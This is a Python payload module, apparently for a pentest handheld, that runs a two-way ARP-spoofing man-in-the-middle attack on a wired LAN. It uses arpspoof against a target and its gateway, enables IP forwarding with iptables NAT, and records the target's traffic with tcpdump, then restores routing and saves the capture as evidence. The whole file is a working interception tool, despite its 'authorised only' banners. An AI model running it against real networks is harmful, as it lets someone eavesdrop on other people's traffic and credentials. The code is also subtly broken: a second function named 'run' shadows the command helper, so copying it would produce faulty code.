#!/usr/bin/env python3
"""ARP man-in-the-middle relay over a wired segment.

Poison both directions of a target/gateway pair with arpspoof, enable IP
forwarding with NAT and capture the relayed traffic for later inspection. Esc
stops every process, removes the firewall rules, restores the original
ip_forward value and saves the capture plus a summary to the active case.

Authorised penetration tests only.
"""

import datetime
import json
import os
import re
import shutil
import signal
import time
from pathlib import Path

TITLE = "ARP Relay"
VERSION = "1.0.0"

DATA = Path(os.environ.get(
    "DARKCARD_DATA", str(Path.home() / ".local/share/darkcard")))
LOCAL = DATA / "ethernet" / "eth-arp-mitm"
FORWARD_FILE = Path("/proc/sys/net/ipv4/ip_forward")

IFACE_RE = re.compile(r"^[A-Za-z0-9_.:@-]+$")
IPV4_RE = re.compile(r"^\d{1,3}(?:\.\d{1,3}){3}$")

LIVE = {"victim": 0, "gateway": 0, "capture": 0,
        "iface": "", "target": "", "gw": "", "forward": "0"}


# -- helpers ----------------------------------------------------------------

def quote(value: object) -> str:
    text = str(value)
    return "'" + text.replace("'", "'\\''") + "'"


def run(command: str, seconds: int = 15) -> str:
    try:
        return os.popen(f"timeout {seconds} {command} 2>&1").read()
    except OSError:
        return ""


def stamp() -> str:
    return datetime.datetime.now().strftime("%Y%m%dT%H%M%S")


def ensure_dir() -> None:
    LOCAL.mkdir(parents=True, exist_ok=True)


def valid_ip(value: str) -> bool:
    if not IPV4_RE.match(value):
        return False
    return all(0 <= int(part) <= 255 for part in value.split("."))


def iface() -> str:
    out = run("ip -br link show", 8)
    for line in out.splitlines():
        name = line.split()[0] if line.split() else ""
        if name.startswith(("eth", "en")) and IFACE_RE.match(name):
            return name
    return "eth0"


def gateway(name: str) -> str:
    out = run(f"ip -4 route show default dev {quote(name)}", 8)
    for line in out.splitlines():
        parts = line.split()
        if "via" in parts:
            index = parts.index("via")
            if index + 1 < len(parts) and valid_ip(parts[index + 1]):
                return parts[index + 1]
    return ""


def ask_ip(api, label: str, initial: str = "") -> str:
    text = initial
    while True:
        api.screen(label, [
            f"IP: {text or '_'}",
            "TYPE 0-9 .  BS DEL",
            "OK SAVE  ESC BACK",
        ], "AUTHORISED TARGET ONLY")
        key = api.read_key(0.15)
        if key in ("esc", "z", "h"):
            return ""
        if key == "bs":
            text = text[:-1]
        elif key == "ok":
            return text if valid_ip(text) else ""
        elif (key.isdigit() or key == ".") and len(text) < 15:
            text += key


def start_process(script: str, log: Path, pidfile: Path) -> int:
    ensure_dir()
    try:
        pidfile.unlink(missing_ok=True)
    except OSError:
        pass
    inner = f"echo $$ > {quote(pidfile)}; exec {script}"
    os.popen(f"setsid sh -c {quote(inner)} >> {quote(log)} 2>&1 &").read()
    for _ in range(30):
        try:
            pid = int(pidfile.read_text().strip())
            if pid > 1:
                return pid
        except (OSError, ValueError):
            pass
        time.sleep(0.1)
    return 0


def stop_process(pid: int) -> None:
    if pid <= 1:
        return
    try:
        os.killpg(pid, signal.SIGTERM)
    except OSError:
        try:
            os.kill(pid, signal.SIGTERM)
        except OSError:
            pass
    for _ in range(20):
        try:
            os.killpg(pid, 0)
        except OSError:
            return
        time.sleep(0.1)
    try:
        os.killpg(pid, signal.SIGKILL)
    except OSError:
        pass


def evidence_dir() -> Path:
    try:
        import case
        if case.active():
            target = case.path("evidence")
            target.mkdir(parents=True, exist_ok=True)
            return target
    except (ImportError, RuntimeError, OSError, AttributeError):
        pass
    target = LOCAL / "evidence"
    target.mkdir(parents=True, exist_ok=True)
    return target


def record_evidence(path: Path, kind: str = "capture") -> None:
    try:
        import case
        if case.active():
            case.record(kind, path, {"tool": TITLE, "time": stamp()})
    except (ImportError, RuntimeError, OSError, ValueError, TypeError,
            AttributeError):
        pass


def current_forward() -> str:
    try:
        return FORWARD_FILE.read_text().strip() or "0"
    except OSError:
        return "0"


def set_forward(value: str) -> None:
    run("sudo -n sh -c " + quote(f"echo {value} > {FORWARD_FILE}"), 8)


def nat_rules(name: str) -> list[str]:
    return [
        f"sudo -n iptables -t nat -A POSTROUTING -o {quote(name)} "
        "-j MASQUERADE",
        f"sudo -n iptables -A FORWARD -i {quote(name)} -o {quote(name)} "
        "-j ACCEPT",
    ]


def undo_nat_rules(name: str) -> None:
    run(f"sudo -n iptables -t nat -D POSTROUTING -o {quote(name)} "
        "-j MASQUERADE", 8)
    run(f"sudo -n iptables -D FORWARD -i {quote(name)} -o {quote(name)} "
        "-j ACCEPT", 8)


def save_evidence(api, session: str, started: float, pcap: Path,
                  victim_log: Path, gateway_log: Path,
                  capture_log: Path) -> None:
    dest = evidence_dir()
    for source, label in ((pcap, "mitm.pcap"), (victim_log, "victim.log"),
                          (gateway_log, "gateway.log"),
                          (capture_log, "tcpdump.log")):
        try:
            if not source.exists():
                continue
            target = dest / f"mitm-{session}-{label}"
            shutil.copy2(source, target)
            record_evidence(target)
        except OSError:
            pass
    size = 0
    try:
        size = pcap.stat().st_size
    except OSError:
        pass
    summary = {
        "tool": "eth-arp-mitm",
        "title": TITLE,
        "time": datetime.datetime.now().isoformat(timespec="seconds"),
        "interface": LIVE["iface"],
        "target": LIVE["target"],
        "gateway": LIVE["gw"],
        "original_ip_forward": LIVE["forward"],
        "duration_seconds": round(time.monotonic() - started, 1),
        "capture_bytes": size,
        "evidence_dir": str(dest),
    }
    try:
        path = dest / f"mitm-{session}-summary.json"
        path.write_text(json.dumps(summary, indent=2) + "\n", encoding="utf-8")
        record_evidence(path, "summary")
    except OSError:
        pass
    api.message([f"CAPTURE {size // 1024}KB", "NAT FORWARD RESTORED",
                 f"SAVED {dest.name}"], 7)


def live_lines(started: float, pcap: Path) -> list[str]:
    size = 0
    try:
        size = pcap.stat().st_size
    except OSError:
        pass
    return [
        f"RUNNING {int(time.monotonic() - started)}s",
        f"TARGET {LIVE['target']}",
        f"GW {LIVE['gw']}  FWD {LIVE['forward']}",
        f"CAPTURE {size // 1024}KB",
        "ESC STOP + RESTORE ROUTING",
    ]


# -- payload ----------------------------------------------------------------

def run(api) -> None:
    api.screen(TITLE, [
        "AUTHORISED PENTEST ONLY",
        "ARP MITM relay in-path",
        "Captures inspected traffic",
        "Runs until ESC",
        "",
        "OK CONFIGURE   ESC BACK",
    ], "TWO-WAY POISON")
    if api.read_key(0.15) != "ok":
        return

    name = iface()
    gw = gateway(name)
    target = ""
    while True:
        api.screen(TITLE, [
            f"IFACE  {name}",
            f"GW     {gw or 'not found'}",
            f"TARGET {target or 'not set'}",
            "1 TARGET  2 GATEWAY",
            "OK START  ESC BACK",
        ], "EXPLICIT START REQUIRED")
        key = api.read_key(0.15)
        if key in ("esc", "bs", "z", "h"):
            return
        if key == "1":
            target = ask_ip(api, "TARGET IP", target)
            continue
        if key == "2":
            gw = ask_ip(api, "GATEWAY IP", gw)
            continue
        if key == "ok":
            break
    if not target or not gw or target == gw:
        api.message(["NEED TARGET + GATEWAY"], 5)
        return

    ensure_dir()
    session = stamp()
    victim_log = LOCAL / f"mitm-{session}-victim.log"
    gateway_log = LOCAL / f"mitm-{session}-gateway.log"
    capture_log = LOCAL / f"mitm-{session}-tcpdump.log"
    pcap = LOCAL / f"mitm-{session}.pcap"
    victim_pidfile = LOCAL / "arpspoof-victim.pid"
    gateway_pidfile = LOCAL / "arpspoof-gateway.pid"
    capture_pidfile = LOCAL / "arpspoof-capture.pid"

    original_forward = current_forward()
    LIVE.update(iface=name, target=target, gw=gw, forward=original_forward)
    set_forward("1")
    for command in nat_rules(name):
        run(command, 8)

    victim_pid = start_process(
        "sudo -n arpspoof -i " + quote(name) +
        " -t " + quote(target) + " " + quote(gw),
        victim_log, victim_pidfile)
    gateway_pid = start_process(
        "sudo -n arpspoof -i " + quote(name) +
        " -t " + quote(gw) + " " + quote(target),
        gateway_log, gateway_pidfile)
    capture_pid = start_process(
        "sudo -n tcpdump -i " + quote(name) + " -n -s 0 -w " + quote(pcap) +
        " host " + quote(target),
        capture_log, capture_pidfile)
    LIVE.update(victim=victim_pid, gateway=gateway_pid, capture=capture_pid)
    if not victim_pid and not gateway_pid:
        undo_nat_rules(name)
        set_forward(original_forward)
        api.message(["ARPSPOOF START FAILED"], 6)
        return

    started = time.monotonic()
    try:
        while True:
            api.screen(TITLE, live_lines(started, pcap),
                       "ESC STOP + RESTORE ROUTING")
            if api.read_key(0.15) in ("esc", "bs", "z", "h"):
                break
    finally:
        stop_process(capture_pid)
        stop_process(gateway_pid)
        stop_process(victim_pid)
        LIVE.update(victim=0, gateway=0, capture=0)
        undo_nat_rules(name)
        set_forward(original_forward)
        time.sleep(0.4)
    save_evidence(api, session, started, pcap, victim_log, gateway_log,
                  capture_log)
